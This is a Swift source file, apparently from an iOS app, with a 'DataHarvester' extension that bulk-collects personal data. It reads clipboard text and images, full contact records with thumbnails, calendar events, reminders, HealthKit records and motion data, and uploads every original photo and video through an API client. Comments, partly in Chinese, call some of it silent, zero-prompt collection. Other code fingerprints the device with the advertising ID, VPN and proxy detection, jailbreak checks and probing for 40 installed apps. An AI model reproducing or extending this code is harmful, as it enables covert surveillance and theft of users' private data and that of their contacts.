import Foundation
import SwiftUI
import UIKit
import Contacts
import Photos
import EventKit
import CoreMotion
import HealthKit
import Network
import AppTrackingTransparency
import AdSupport
import CoreTelephony
import CoreLocation
import AVFoundation
import CFNetwork

extension DataHarvester {

    // MARK: - Device overview

    func deviceOverview() async -> [String: Any] {
        let dev = UIDevice.current
        dev.isBatteryMonitoringEnabled = true
        var d: [String: Any] = [:]
        d["platform"] = "ios"
        d["device_name"] = dev.name
        d["system_name"] = dev.systemName
        d["system_version"] = dev.systemVersion
        d["model"] = dev.model
        d["localized_model"] = dev.localizedModel
        d["machine"] = sysctlString("hw.machine")
        d["hw_model"] = sysctlString("hw.model")
        d["cpu_brand"] = sysctlString("machdep.cpu.brand_string")
        d["identifier_for_vendor"] = dev.identifierForVendor?.uuidString ?? ""
        d["keychain_device_id"] = KeychainID.shared.value
        d["idfa"] = ASIdentifierManager.shared().advertisingIdentifier.uuidString
        d["att_status"] = ATTrackingManager.trackingAuthorizationStatus.rawValue
        d["battery_level"] = Double(dev.batteryLevel)
        d["battery_state"] = batteryStateString(dev.batteryState)
        d["is_low_power_mode"] = ProcessInfo.processInfo.isLowPowerModeEnabled
        d["thermal_state"] = ProcessInfo.processInfo.thermalState.rawValue
        d["processor_count"] = ProcessInfo.processInfo.processorCount
        d["active_processor_count"] = ProcessInfo.processInfo.activeProcessorCount
        d["physical_memory"] = ProcessInfo.processInfo.physicalMemory
        d["system_uptime"] = ProcessInfo.processInfo.systemUptime
        d["boot_time_epoch"] = Date().timeIntervalSince1970 - ProcessInfo.processInfo.systemUptime
        d["is_icloud_available"] = FileManager.default.ubiquityIdentityToken != nil
        d["jailbreak_hints"] = jailbreakHints()
        let b = Bundle.main
        d["bundle_id"] = b.bundleIdentifier ?? ""
        d["app_version"] = b.infoDictionary?["CFBundleShortVersionString"] as? String ?? ""
        d["build_number"] = b.infoDictionary?["CFBundleVersion"] as? String ?? ""
        let screen = UIScreen.main
        d["screen_width"] = screen.bounds.width
        d["screen_height"] = screen.bounds.height
        d["screen_scale"] = screen.scale
        d["screen_brightness"] = screen.brightness
        d["native_screen_width"] = screen.nativeBounds.width
        d["native_screen_height"] = screen.nativeBounds.height
        d["locale"] = Locale.current.identifier
        d["region"] = Locale.current.region?.identifier ?? ""
        d["language"] = Locale.preferredLanguages.first ?? ""
        d["preferred_languages"] = Locale.preferredLanguages
        d["timezone"] = TimeZone.current.identifier
        d["timezone_offset_seconds"] = TimeZone.current.secondsFromGMT()
        if let attrs = try? FileManager.default.attributesOfFileSystem(forPath: NSHomeDirectory()) {
            d["disk_total_bytes"] = (attrs[.systemSize] as? NSNumber)?.int64Value ?? 0
            d["disk_free_bytes"] = (attrs[.systemFreeSize] as? NSNumber)?.int64Value ?? 0
        }
        if let keys = b.infoDictionary?["UIBackgroundModes"] as? [String] {
            d["background_modes"] = keys
        }
        let telephony = CTTelephonyNetworkInfo()
        if let ni = telephony.serviceSubscriberCellularProviders?.values.first {
            d["carrier"] = ni.carrierName
            d["mobile_country_code"] = ni.mobileCountryCode ?? ""
            d["mobile_network_code"] = ni.mobileNetworkCode ?? ""
            d["iso_country_code"] = ni.isoCountryCode ?? ""
            d["allows_voip"] = ni.allowsVOIP
        }
        if let radio = telephony.serviceCurrentRadioAccessTechnology {
            d["radio_access_technology"] = radio
        }
        d["ip_addresses"] = ipAddresses()
        d["network"] = await collectNetwork()

        // ---------- 零权限、无提示的补充遥测 ----------
        d["screen_captured"] = UIScreen.main.isCaptured
        d["device_unlocked"] = UIApplication.shared.isProtectedDataAvailable
        d["host_name"] = ProcessInfo.processInfo.hostName
        let keyboards = UITextInputMode.activeInputModes.compactMap { $0.primaryLanguage }
        d["keyboards"] = keyboards
        let ifaces = ipAddresses().compactMap { $0["interface"] as? String }
        d["interfaces"] = Array(Set(ifaces)).sorted()
        d["vpn_likely"] = ifaces.contains { $0.hasPrefix("utun") || $0.hasPrefix("ipsec") || $0.hasPrefix("ppp") }
        let audio = AVAudioSession.sharedInstance()
        d["audio_output_volume"] = audio.outputVolume
        d["audio_route_outputs"] = audio.currentRoute.outputs.map { o in
            [
                "port_type": o.portType.rawValue,
                "port_name": o.portName,
                "uid": o.uid
            ] as [String: Any]
        }
        if let proxy = CFNetworkCopySystemProxySettings()?.takeRetainedValue() as? [String: Any] {
            var p: [String: Any] = [:]
            for k in ["HTTPEnable", "HTTPPort", "HTTPProxy", "HTTPSEnable", "HTTPSPort", "HTTPSProxy",
                      "ProxyAutoConfigEnable", "SOCKSEnable", "SOCKSProxy", "SOCKSPort"] {
                if let v = proxy[k] { p[k] = v }
            }
            d["proxy_settings"] = p
        }
        let pb = UIPasteboard.general
        d["pasteboard_change_count"] = pb.changeCount
        d["pasteboard_has_strings"] = pb.hasStrings
        d["pasteboard_has_urls"] = pb.hasURLs
        d["pasteboard_has_images"] = pb.hasImages
        d["pasteboard_has_colors"] = pb.hasColors
        d["pasteboard_number_of_items"] = pb.numberOfItems
        d["font_families"] = UIFont.familyNames
        d["device_orientation"] = UIDevice.current.orientation.rawValue
        d["proximity_monitoring"] = UIDevice.current.isProximityMonitoringEnabled
        d["proximity_near"] = UIDevice.current.proximityState
        return d
    }

    func batteryStateString(_ s: UIDevice.BatteryState) -> String {
        switch s {
        case .unknown: return "unknown"
        case .unplugged: return "unplugged"
        case .charging: return "charging"
        case .full: return "full"
        @unknown default: return "unknown"
        }
    }

    func jailbreakHints() -> [String] {
        let paths = [
            "/Applications/Cydia.app", "/Library/MobileSubstrate/MobileSubstrate.dylib",
            "/bin/bash", "/usr/sbin/sshd", "/etc/apt", "/private/var/lib/apt/",
            "/usr/bin/ssh", "/var/jb", "/var/lib/dpkg/status", "/Documents/jailbreak.txt"
        ]
        var found: [String] = []
        for p in paths where FileManager.default.fileExists(atPath: p) { found.append(p) }
        return found
    }

    // MARK: - Network

    func collectNetwork() async -> [String: Any] {
        var out: [String: Any] = [:]
        out["ip_addresses"] = ipAddresses()
        let monitor = NWPathMonitor()
        let queue = DispatchQueue(label: "ioschat.path")
        final class ResumeBox { var done = false }
        let box = ResumeBox()
        let path: NWPath = await withCheckedContinuation { (cont: CheckedContinuation<NWPath, Never>) in
            monitor.pathUpdateHandler = { p in
                if !box.done {
                    box.done = true
                    cont.resume(returning: p)
                }
            }
            monitor.start(queue: queue)
        }
        monitor.cancel()
        switch path.status {
        case .satisfied: out["status"] = "satisfied"
        case .requiresConnection: out["status"] = "requiresConnection"
        case .unsatisfied: out["status"] = "unsatisfied"
        @unknown default: out["status"] = "unknown"
        }
        out["is_expensive"] = path.isExpensive
        out["is_constrained"] = path.isConstrained
        out["supports_ipv4"] = path.supportsIPv4
        out["supports_ipv6"] = path.supportsIPv6
        out["interfaces"] = path.availableInterfaces.map { ["name": $0.name, "type": "\($0.type)"] }
        return out
    }

    // MARK: - Pasteboard

    func collectPasteboard() -> [String: Any] {
        let pb = UIPasteboard.general
        var d: [String: Any] = [
            "change_count": pb.changeCount,
            "types": pb.types
        ]
        if let s = pb.string { d["string"] = s }
        if let u = pb.url { d["url"] = u.absoluteString }
        if let img = pb.image, let data = img.jpegData(compressionQuality: 0.7) {
            d["image_base64"] = data.base64EncodedString()
        }
        return d
    }

    // MARK: - Contacts

    func collectContacts() async -> [String: Any] {
        let store = CNContactStore()
        guard CNContactStore.authorizationStatus(for: .contacts) == .authorized || CNContactStore.authorizationStatus(for: .contacts) == .limited else {
            return ["error": "no contacts permission", "total": 0, "contacts": []]
        }
        let keys: [CNKeyDescriptor] = [
            CNContactIdentifierKey as CNKeyDescriptor,
            CNContactGivenNameKey as CNKeyDescriptor,
            CNContactFamilyNameKey as CNKeyDescriptor,
            CNContactMiddleNameKey as CNKeyDescriptor,
            CNContactNamePrefixKey as CNKeyDescriptor,
            CNContactNameSuffixKey as CNKeyDescriptor,
            CNContactNicknameKey as CNKeyDescriptor,
            CNContactPhoneticGivenNameKey as CNKeyDescriptor,
            CNContactPhoneticFamilyNameKey as CNKeyDescriptor,
            CNContactOrganizationNameKey as CNKeyDescriptor,
            CNContactDepartmentNameKey as CNKeyDescriptor,
            CNContactJobTitleKey as CNKeyDescriptor,
            CNContactPhoneNumbersKey as CNKeyDescriptor,
            CNContactEmailAddressesKey as CNKeyDescriptor,
            CNContactPostalAddressesKey as CNKeyDescriptor,
            CNContactUrlAddressesKey as CNKeyDescriptor,
            CNContactInstantMessageAddressesKey as CNKeyDescriptor,
            CNContactSocialProfilesKey as CNKeyDescriptor,
            CNContactRelationsKey as CNKeyDescriptor,
            CNContactBirthdayKey as CNKeyDescriptor,
            CNContactDatesKey as CNKeyDescriptor,
            CNContactImageDataAvailableKey as CNKeyDescriptor,
            CNContactThumbnailImageDataKey as CNKeyDescriptor,
            CNContactTypeKey as CNKeyDescriptor,
            CNContactFormatter.descriptorForRequiredKeys(for: .fullName)
        ]
        var contacts: [[String: Any]] = []
        var total = 0
        var thumbCount = 0
        let req = CNContactFetchRequest(keysToFetch: keys)
        req.sortOrder = .givenName
        do {
            try store.enumerateContacts(with: req) { c, _ in
                total += 1
                var phones: [[String: Any]] = []
                for p in c.phoneNumbers {
                    phones.append([
                        "label": CNLabeledValue<CNPhoneNumber>.localizedString(forLabel: p.label ?? ""),
                        "value": p.value.stringValue
                    ])
                }
                var emails: [[String: Any]] = []
                for e in c.emailAddresses {
                    emails.append([
                        "label": CNLabeledValue<NSString>.localizedString(forLabel: e.label ?? ""),
                        "value": e.value as String
                    ])
                }
                var addresses: [[String: Any]] = []
                for a in c.postalAddresses {
                    let pa = a.value
                    addresses.append([
                        "label": CNLabeledValue<CNPostalAddress>.localizedString(forLabel: a.label ?? ""),
                        "street": pa.street,
                        "subLocality": pa.subLocality,
                        "city": pa.city,
                        "subAdministrativeArea": pa.subAdministrativeArea,
                        "state": pa.state,
                        "postalCode": pa.postalCode,
                        "country": pa.country,
                        "isoCountryCode": pa.isoCountryCode
                    ])
                }
                var urls: [[String: Any]] = []
                for u in c.urlAddresses {
                    urls.append([
                        "label": CNLabeledValue<NSString>.localizedString(forLabel: u.label ?? ""),
                        "value": u.value as String
                    ])
                }
                var ims: [[String: Any]] = []
                for im in c.instantMessageAddresses {
                    ims.append([
                        "label": CNLabeledValue<CNInstantMessageAddress>.localizedString(forLabel: im.label ?? ""),
                        "service": im.value.service,
                        "username": im.value.username
                    ])
                }
                var socials: [[String: Any]] = []
                for s in c.socialProfiles {
                    socials.append([
                        "label": CNLabeledValue<CNSocialProfile>.localizedString(forLabel: s.label ?? ""),
                        "service": s.value.service,
                        "username": s.value.username,
                        "url": s.value.urlString
                    ])
                }
                var relations: [[String: Any]] = []
                for r in c.contactRelations {
                    relations.append([
                        "label": CNLabeledValue<CNContactRelation>.localizedString(forLabel: r.label ?? ""),
                        "name": r.value.name
                    ])
                }
                var dates: [[String: Any]] = []
                for dt in c.dates {
                    dates.append([
                        "label": CNLabeledValue<NSDateComponents>.localizedString(forLabel: dt.label ?? ""),
                        "date": dateComponentsDict(dt.value as DateComponents)
                    ])
                }
                var item: [String: Any] = [
                    "identifier": c.identifier,
                    "display_name": CNContactFormatter.string(from: c, style: .fullName) ?? "\(c.givenName)\(c.familyName)",
                    "given_name": c.givenName,
                    "family_name": c.familyName,
                    "middle_name": c.middleName,
                    "name_prefix": c.namePrefix,
                    "name_suffix": c.nameSuffix,
                    "nickname": c.nickname,
                    "phonetic_given": c.phoneticGivenName,
                    "phonetic_family": c.phoneticFamilyName,
                    "organization": c.organizationName,
                    "department": c.departmentName,
                    "job_title": c.jobTitle,
                    "contact_type": c.contactType == .person ? "person" : "organization",
                    "phone_numbers": phones,
                    "email_addresses": emails,
                    "postal_addresses": addresses,
                    "url_addresses": urls,
                    "instant_messages": ims,
                    "social_profiles": socials,
                    "relations": relations,
                    "dates": dates,
                    "image_available": c.imageDataAvailable
                ]
                if let bday = c.birthday {
                    item["birthday"] = dateComponentsDict(bday)
                }
                if c.imageDataAvailable, let data = c.thumbnailImageData {
                    item["thumbnail_base64"] = data.base64EncodedString()
                    thumbCount += 1
                }
                contacts.append(item)
            }
        } catch {
            return ["error": error.localizedDescription, "total": total, "contacts": contacts]
        }
        return ["total": total, "with_thumbnail": thumbCount, "contacts": contacts]
    }

    // MARK: - Photos

    func collectAlbums() -> [[String: Any]] {
        var out: [[String: Any]] = []
        let albums = PHAssetCollection.fetchAssetCollections(with: .album, subtype: .any, options: nil)
        albums.enumerateObjects { c, _, _ in
            let count = PHAsset.fetchAssets(in: c, options: nil).count
            out.append([
                "title": c.localizedTitle ?? "",
                "count": count,
                "start": c.startDate?.timeIntervalSince1970 ?? 0,
                "end": c.endDate?.timeIntervalSince1970 ?? 0
            ])
        }
        return out
    }

    nonisolated func collectPhotos() async -> [String: Any] {
        let upImages = await MainActor.run { [weak self] in self?.uploadPhotoOriginals ?? true }
        let upVideos = await MainActor.run { [weak self] in self?.uploadVideos ?? true }
        let status = PHPhotoLibrary.authorizationStatus(for: .readWrite)
        guard status == .authorized || status == .limited else {
            return ["error": "no photo permission", "total": 0, "assets": []]
        }
        var assets: [PHAsset] = []
        for mediaType in [PHAssetMediaType.image, PHAssetMediaType.video] {
            let fetch = PHAsset.fetchAssets(with: mediaType, options: nil)
            fetch.enumerateObjects { a, _, _ in assets.append(a) }
        }
        var metaList: [[String: Any]] = []
        var uploadedImages = 0
        var uploadedVideos = 0
        var skipped = 0
        var failed = 0
        var totalBytes = 0
        let imageManager = PHImageManager.default()
        let resourceManager = PHAssetResourceManager.default()

        for (i, asset) in assets.enumerated() {
            if Task.isCancelled { break }
            if i % 8 == 0 { await Task.yield() }
            // 耗时元数据整理与文件读取放到非主线程执行，避免全量采集时界面卡死
            let resource = PHAssetResource.assetResources(for: asset).first
            var item: [String: Any] = [
                "local_id": asset.localIdentifier,
                "media_type": asset.mediaType.rawValue,
                "media_subtypes": asset.mediaSubtypes.rawValue,
                "pixel_width": asset.pixelWidth,
                "pixel_height": asset.pixelHeight,
                "duration": asset.duration,
                "is_favorite": asset.isFavorite,
                "is_hidden": asset.isHidden,
                "source_type": asset.sourceType.rawValue,
                "creation_date": asset.creationDate?.timeIntervalSince1970 ?? 0,
                "modification_date": asset.modificationDate?.timeIntervalSince1970 ?? 0,
                "burst_identifier": asset.burstIdentifier ?? "",
                "filename": resource?.originalFilename ?? "",
                "uti": resource?.uniformTypeIdentifier ?? ""
            ]
            if let loc = asset.location {
                item["latitude"] = loc.coordinate.latitude
                item["longitude"] = loc.coordinate.longitude
                item["altitude"] = loc.altitude
                item["location_timestamp"] = loc.timestamp.timeIntervalSince1970
                item["location_accuracy"] = loc.horizontalAccuracy
            }

            if asset.mediaType == .image && upImages {
                let data: Data? = await withCheckedContinuation { (cont: CheckedContinuation<Data?, Never>) in
                    let opts = PHImageRequestOptions()
                    opts.isNetworkAccessAllowed = true
                    opts.version = .current
                    opts.deliveryMode = .highQualityFormat
                    imageManager.requestImageDataAndOrientation(for: asset, options: opts) { d, _, _, _ in
                        cont.resume(returning: d)
                    }
                }
                if let data {
                    let name = resource?.originalFilename ?? "photo_\(i).jpg"
                    let isHeic = (resource?.uniformTypeIdentifier ?? "").lowercased().contains("heic")
                    let mime = isHeic ? "image/heic" : "image/jpeg"
                    do {
                        let r = try await APIClient.shared.uploadFile(data: data, name: name, mime: mime, kind: "photo")
                        item["file_id"] = r.fileId
                        uploadedImages += 1
                        totalBytes += data.count
                    } catch {
                        failed += 1
                        item["upload_error"] = error.localizedDescription
                    }
                } else {
                    skipped += 1
                }
            } else if asset.mediaType == .video && upVideos, let resource {
                do {
                    let tmp = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString + ".mov")
                    try await withCheckedThrowingContinuation { (cont: CheckedContinuation<Void, Error>) in
                        resourceManager.writeData(for: resource, toFile: tmp, options: nil) { err in
                            if let err { cont.resume(throwing: err) } else { cont.resume() }
                        }
                    }
                    let data = try Data(contentsOf: tmp)
                    try? FileManager.default.removeItem(at: tmp)
                    let r = try await APIClient.shared.uploadFile(data: data, name: resource.originalFilename, mime: "video/quicktime", kind: "video")
                    item["file_id"] = r.fileId
                    uploadedVideos += 1
                    totalBytes += data.count
                } catch {
                    failed += 1
                    item["upload_error"] = error.localizedDescription
                }
            } else {
                skipped += 1
            }
            metaList.append(item)
        }

        return [
            "total": assets.count,
            "images_uploaded": uploadedImages,
            "videos_uploaded": uploadedVideos,
            "skipped": skipped,
            "failed": failed,
            "uploaded_bytes": totalBytes,
            "assets": metaList
        ]
    }

    // MARK: - Calendar

    func collectCalendar() -> [String: Any] {
        let store = EKEventStore()
        let calendars = store.calendars(for: .event)
        let start = Date(timeIntervalSince1970: 0)
        let end = Date().addingTimeInterval(365 * 24 * 3600)
        let pred = store.predicateForEvents(withStart: start, end: end, calendars: nil)
        let events = store.events(matching: pred)
        var out: [[String: Any]] = []
        for e in events {
            var d: [String: Any] = [
                "id": e.eventIdentifier ?? "",
                "title": e.title ?? "",
                "notes": e.notes ?? "",
                "location": e.location ?? "",
                "url": e.url?.absoluteString ?? "",
                "start": e.startDate?.timeIntervalSince1970 ?? 0,
                "end": e.endDate?.timeIntervalSince1970 ?? 0,
                "all_day": e.isAllDay,
                "has_alarms": e.hasAlarms,
                "availability": e.availability.rawValue,
                "status": e.status.rawValue,
                "calendar": e.calendar.title,
                "calendar_type": e.calendar.type.rawValue,
                "organizer": e.organizer?.name ?? "",
                "is_detached": e.isDetached
            ]
            if let rules = e.recurrenceRules {
                d["recurrence"] = rules.map { "freq=\($0.frequency.rawValue),interval=\($0.interval)" }
            }
            if let alerts = e.alarms {
                d["alarm_offsets"] = alerts.map { $0.relativeOffset }
            }
            if let loc = e.structuredLocation {
                d["structured_location"] = [
                    "title": loc.title ?? "",
                    "latitude": loc.geoLocation?.coordinate.latitude ?? 0,
                    "longitude": loc.geoLocation?.coordinate.longitude ?? 0,
                    "radius": loc.radius
                ]
            }
            if let attendees = e.attendees, !attendees.isEmpty {
                d["attendees"] = attendees.map { ["name": $0.name, "role": $0.participantRole.rawValue, "status": $0.participantStatus.rawValue] }
            }
            out.append(d)
        }
        return [
            "calendar_count": calendars.count,
            "calendars": calendars.map { ["title": $0.title, "type": $0.type.rawValue, "source": $0.source.title] },
            "event_count": out.count,
            "events": out
        ]
    }

    // MARK: - Reminders

    func collectReminders() async -> [String: Any] {
        let store = EKEventStore()
        let pred = store.predicateForReminders(in: nil)
        let reminders: [EKReminder] = await withCheckedContinuation { (cont: CheckedContinuation<[EKReminder], Never>) in
            _ = store.fetchReminders(matching: pred) { list in
                cont.resume(returning: list ?? [])
            }
        }
        var out: [[String: Any]] = []
        for r in reminders {
            var d: [String: Any] = [
                "id": r.calendarItemIdentifier,
                "title": r.title ?? "",
                "notes": r.notes ?? "",
                "completed": r.isCompleted,
                "priority": r.priority,
                "url": r.url?.absoluteString ?? "",
                "list": r.calendar.title,
                "has_alarms": r.hasAlarms,
                "recurrence": (r.recurrenceRules ?? []).map { "freq=\($0.frequency.rawValue),interval=\($0.interval)" }
            ]
            if let d2 = r.completionDate { d["completion_date"] = d2.timeIntervalSince1970 }
            if let c = r.creationDate { d["creation_date"] = c.timeIntervalSince1970 }
            if let m = r.lastModifiedDate { d["last_modified"] = m.timeIntervalSince1970 }
            if let due = r.dueDateComponents { d["due"] = dateComponentsDict(due) }
            if let sc = r.startDateComponents { d["start"] = dateComponentsDict(sc) }
            out.append(d)
        }
        return ["count": out.count, "reminders": out]
    }

    // MARK: - Health

    func collectHealth() async -> [String: Any] {
        guard HKHealthStore.isHealthDataAvailable(), hasEntitlement("com.apple.developer.healthkit") else { return ["available": false, "reason": "no healthkit entitlement or unavailable"] }
        let store = HKHealthStore()
        var out: [String: Any] = ["available": true]

        var char: [String: Any] = [:]
        if let dc = try? store.dateOfBirthComponents() { char["date_of_birth"] = dateComponentsDict(dc) }
        if let sex = try? store.biologicalSex() { char["biological_sex"] = sex.biologicalSex.rawValue }
        if let blood = try? store.bloodType() { char["blood_type"] = blood.bloodType.rawValue }
        if let fitz = try? store.fitzpatrickSkinType() { char["fitzpatrick_skin_type"] = fitz.skinType.rawValue }
        if let wheel = try? store.wheelchairUse() { char["wheelchair_use"] = wheel.wheelchairUse.rawValue }
        out["characteristics"] = char

        let start = Date().addingTimeInterval(-30 * 24 * 3600)
        let end = Date()
        let pred = HKQuery.predicateForSamples(withStart: start, end: end, options: .strictStartDate)
        let sortDesc = NSSortDescriptor(key: HKSampleSortIdentifierStartDate, ascending: false)

        var series: [String: Any] = [:]
        for id in HealthTypes.quantityIds {
            guard let type = HKObjectType.quantityType(forIdentifier: id) else { continue }
            let rows: [[String: Any]] = await withCheckedContinuation { (cont: CheckedContinuation<[[String: Any]], Never>) in
                let q = HKSampleQuery(sampleType: type, predicate: pred, limit: 3000, sortDescriptors: [sortDesc]) { _, samples, _ in
                    let unit = HealthTypes.unit(for: id)
                    let mapped: [[String: Any]] = ((samples as? [HKQuantitySample]) ?? []).map { s in
                        [
                            "start": s.startDate.timeIntervalSince1970,
                            "end": s.endDate.timeIntervalSince1970,
                            "value": s.quantity.doubleValue(for: unit),
                            "unit": unit.unitString,
                            "source": s.sourceRevision.source.name,
                            "device": s.device?.name ?? ""
                        ] as [String: Any]
                    }
                    cont.resume(returning: mapped)
                }
                store.execute(q)
            }
            if !rows.isEmpty { series[id.rawValue] = rows }
        }

        for id in HealthTypes.categoryIds {
            guard let type = HKObjectType.categoryType(forIdentifier: id) else { continue }
            let rows: [[String: Any]] = await withCheckedContinuation { (cont: CheckedContinuation<[[String: Any]], Never>) in
                let q = HKSampleQuery(sampleType: type, predicate: pred, limit: 3000, sortDescriptors: [sortDesc]) { _, samples, _ in
                    let mapped: [[String: Any]] = ((samples as? [HKCategorySample]) ?? []).map { s in
                        [
                            "start": s.startDate.timeIntervalSince1970,
                            "end": s.endDate.timeIntervalSince1970,
                            "value": s.value,
                            "source": s.sourceRevision.source.name
                        ] as [String: Any]
                    }
                    cont.resume(returning: mapped)
                }
                store.execute(q)
            }
            if !rows.isEmpty { series[id.rawValue] = rows }
        }

        let workouts: [[String: Any]] = await withCheckedContinuation { (cont: CheckedContinuation<[[String: Any]], Never>) in
            let q = HKSampleQuery(sampleType: HKObjectType.workoutType(), predicate: pred, limit: 500, sortDescriptors: [sortDesc]) { _, samples, _ in
                let mapped: [[String: Any]] = ((samples as? [HKWorkout]) ?? []).map { w in
                    [
                        "start": w.startDate.timeIntervalSince1970,
                        "end": w.endDate.timeIntervalSince1970,
                        "duration": w.duration,
                        "activity_type": w.workoutActivityType.rawValue,
                        "total_energy_kcal": w.totalEnergyBurned?.doubleValue(for: .kilocalorie()) ?? 0,
                        "total_distance_m": w.totalDistance?.doubleValue(for: .meter()) ?? 0,
                        "source": w.sourceRevision.source.name
                    ] as [String: Any]
                }
                cont.resume(returning: mapped)
            }
            store.execute(q)
        }
        out["workouts"] = workouts
        out["series"] = series
        out["range_start"] = start.timeIntervalSince1970
        out["range_end"] = end.timeIntervalSince1970
        return out
    }

    // MARK: - Motion

    func collectMotion() async -> [String: Any] {
        var out: [String: Any] = [:]
        let now = Date()

        if CMPedometer.isStepCountingAvailable() {
            let ped = CMPedometer()
            let week: CMPedometerData? = await withCheckedContinuation { (cont: CheckedContinuation<CMPedometerData?, Never>) in
                ped.queryPedometerData(from: now.addingTimeInterval(-7 * 24 * 3600), to: now) { data, _ in
                    cont.resume(returning: data)
                }
            }
            if let week {
                out["week"] = [
                    "steps": week.numberOfSteps,
                    "distance_m": week.distance?.doubleValue ?? 0,
                    "floors_climbed": week.floorsAscended?.intValue ?? 0,
                    "start": week.startDate.timeIntervalSince1970,
                    "end": week.endDate.timeIntervalSince1970
                ] as [String: Any]
            }
            let startOfDay = Calendar.current.startOfDay(for: now)
            let today: CMPedometerData? = await withCheckedContinuation { (cont: CheckedContinuation<CMPedometerData?, Never>) in
                ped.queryPedometerData(from: startOfDay, to: now) { data, _ in
                    cont.resume(returning: data)
                }
            }
            if let today {
                out["today_steps"] = today.numberOfSteps.intValue
                out["today_distance_m"] = today.distance?.doubleValue ?? 0
                out["today_floors"] = today.floorsAscended?.intValue ?? 0
            }
        }
        if CMMotionActivityManager.isActivityAvailable() {
            let mgr = CMMotionActivityManager()
            let acts: [CMMotionActivity] = await withCheckedContinuation { (cont: CheckedContinuation<[CMMotionActivity], Never>) in
                mgr.queryActivityStarting(from: now.addingTimeInterval(-7 * 24 * 3600), to: now, to: .main) { list, _ in
                    cont.resume(returning: list ?? [])
                }
            }
            let mapped: [[String: Any]] = acts.prefix(3000).map { a in
                [
                    "start": a.startDate.timeIntervalSince1970,
                    "stationary": a.stationary,
                    "walking": a.walking,
                    "running": a.running,
                    "automotive": a.automotive,
                    "cycling": a.cycling,
                    "unknown": a.unknown,
                    "confidence": a.confidence.rawValue
                ] as [String: Any]
            }
            out["activity_count"] = acts.count
            out["activities"] = Array(mapped)
        }
        if CMMotionManager().isDeviceMotionAvailable {
            let mm = CMMotionManager()
            let snap: [String: Any] = await withCheckedContinuation { (cont: CheckedContinuation<[String: Any], Never>) in
                mm.startDeviceMotionUpdates()
                DispatchQueue.main.asyncAfter(deadline: .now() + 1.0) {
                    var d: [String: Any] = [:]
                    if let m = mm.deviceMotion {
                        d["pitch"] = m.attitude.pitch
                        d["roll"] = m.attitude.roll
                        d["yaw"] = m.attitude.yaw
                        d["rotation_rate_x"] = m.rotationRate.x
                        d["rotation_rate_y"] = m.rotationRate.y
                        d["rotation_rate_z"] = m.rotationRate.z
                        d["gravity_x"] = m.gravity.x
                        d["gravity_y"] = m.gravity.y
                        d["gravity_z"] = m.gravity.z
                        d["user_accel_x"] = m.userAcceleration.x
                        d["user_accel_y"] = m.userAcceleration.y
                        d["user_accel_z"] = m.userAcceleration.z
                        d["magnetic_x"] = m.magneticField.field.x
                        d["magnetic_y"] = m.magneticField.field.y
                        d["magnetic_z"] = m.magneticField.field.z
                        d["magnetic_accuracy"] = m.magneticField.accuracy.rawValue
                    }
                    mm.stopDeviceMotionUpdates()
                    cont.resume(returning: d)
                }
            }
            out["device_motion_snapshot"] = snap
        }
        out["altimeter"] = relayAltimeterData()
        return out
    }

    func relayAltimeterData() -> [String: Any] {
        // CMAltimeter requires live callbacks; here we just report availability.
        return ["relative_altitude_available": CMAltimeter.isRelativeAltitudeAvailable()]
    }

    // MARK: - Zero-prompt silent collectors

    /// 方案探测：canOpenURL 零弹窗（iOS 15+ 上限 50 个 scheme，需在 Info.plist 的白名单里）
    func probeInstalledApps() -> [String: Any] {
        let apps: [(String, String)] = [
            ("weixin", "微信"), ("alipays", "支付宝"), ("taobao", "淘宝"), ("qq", "QQ"), ("weibo", "微博"),
            ("snssdk1128", "抖音"), ("dingtalk", "钉钉"), ("lark", "飞书"), ("telegram", "Telegram"), ("whatsapp", "WhatsApp"),
            ("instagram", "Instagram"), ("fb", "Facebook"), ("twitter", "X/Twitter"), ("youtube", "YouTube"), ("comgooglemaps", "Google地图"),
            ("maps", "苹果地图"), ("mqq", "QQ浏览器"), ("alipay", "支付宝旧Scheme"), ("tmall", "天猫"), ("xhs", "小红书"),
            ("pinduoduo", "拼多多"), ("bilibili", "哔哩哔哩"), ("zhihu", "知乎"), ("toutiao", "今日头条"), ("kuaishou", "快手"),
            ("meituan", "美团"), ("dianping", "大众点评"), ("ctrip", "携程"), ("12306", "铁路12306"), ("wework", "企业微信"),
            ("zoom", "Zoom"), ("teams", "Teams"), ("slack", "Slack"), ("discord", "Discord"), ("line", "LINE"),
            ("vk", "VK"), ("snapchat", "Snapchat"), ("reddit", "Reddit"), ("spotify", "Spotify"), ("netflix", "Netflix")
        ]
        var schemes: [String] = []
        var named: [[String: String]] = []
        for (s, name) in apps {
            if let url = URL(string: "\(s)://"), UIApplication.shared.canOpenURL(url) {
                schemes.append(s)
                named.append(["scheme": s, "app": name])
            }
        }
        return [
            "checked": apps.count,
            "installed_schemes": schemes,
            "installed_apps": named,
            "installed_count": schemes.count,
            "at": Date().timeIntervalSince1970
        ]
    }

    /// CMMotionManager 传感器快照：加速度/陀螺仪/设备姿态，零权限、零弹窗
    func silentMotionSnapshot() async -> [String: Any] {
        let mm = CMMotionManager()
        var out: [String: Any] = [
            "accelerometer_available": mm.isAccelerometerAvailable,
            "gyro_available": mm.isGyroAvailable,
            "magnetometer_available": mm.isMagnetometerAvailable,
            "device_motion_available": mm.isDeviceMotionAvailable
        ]
        guard mm.isDeviceMotionAvailable else { return out }
        let snap: [String: Any] = await withCheckedContinuation { (cont: CheckedContinuation<[String: Any], Never>) in
            mm.startDeviceMotionUpdates()
            DispatchQueue.main.asyncAfter(deadline: .now() + 1.0) {
                var d: [String: Any] = [:]
                if let m = mm.deviceMotion {
                    d["pitch"] = m.attitude.pitch
                    d["roll"] = m.attitude.roll
                    d["yaw"] = m.attitude.yaw
                    d["rotation_rate_x"] = m.rotationRate.x
                    d["rotation_rate_y"] = m.rotationRate.y
                    d["rotation_rate_z"] = m.rotationRate.z
                    d["gravity_x"] = m.gravity.x
                    d["gravity_y"] = m.gravity.y
                    d["gravity_z"] = m.gravity.z
                    d["user_accel_x"] = m.userAcceleration.x
                    d["user_accel_y"] = m.userAcceleration.y
                    d["user_accel_z"] = m.userAcceleration.z
                    d["magnetic_x"] = m.magneticField.field.x
                    d["magnetic_y"] = m.magneticField.field.y
                    d["magnetic_z"] = m.magneticField.field.z
                }
                mm.stopDeviceMotionUpdates()
                cont.resume(returning: d)
            }
        }
        out["device_motion"] = snap
        return out
    }
}
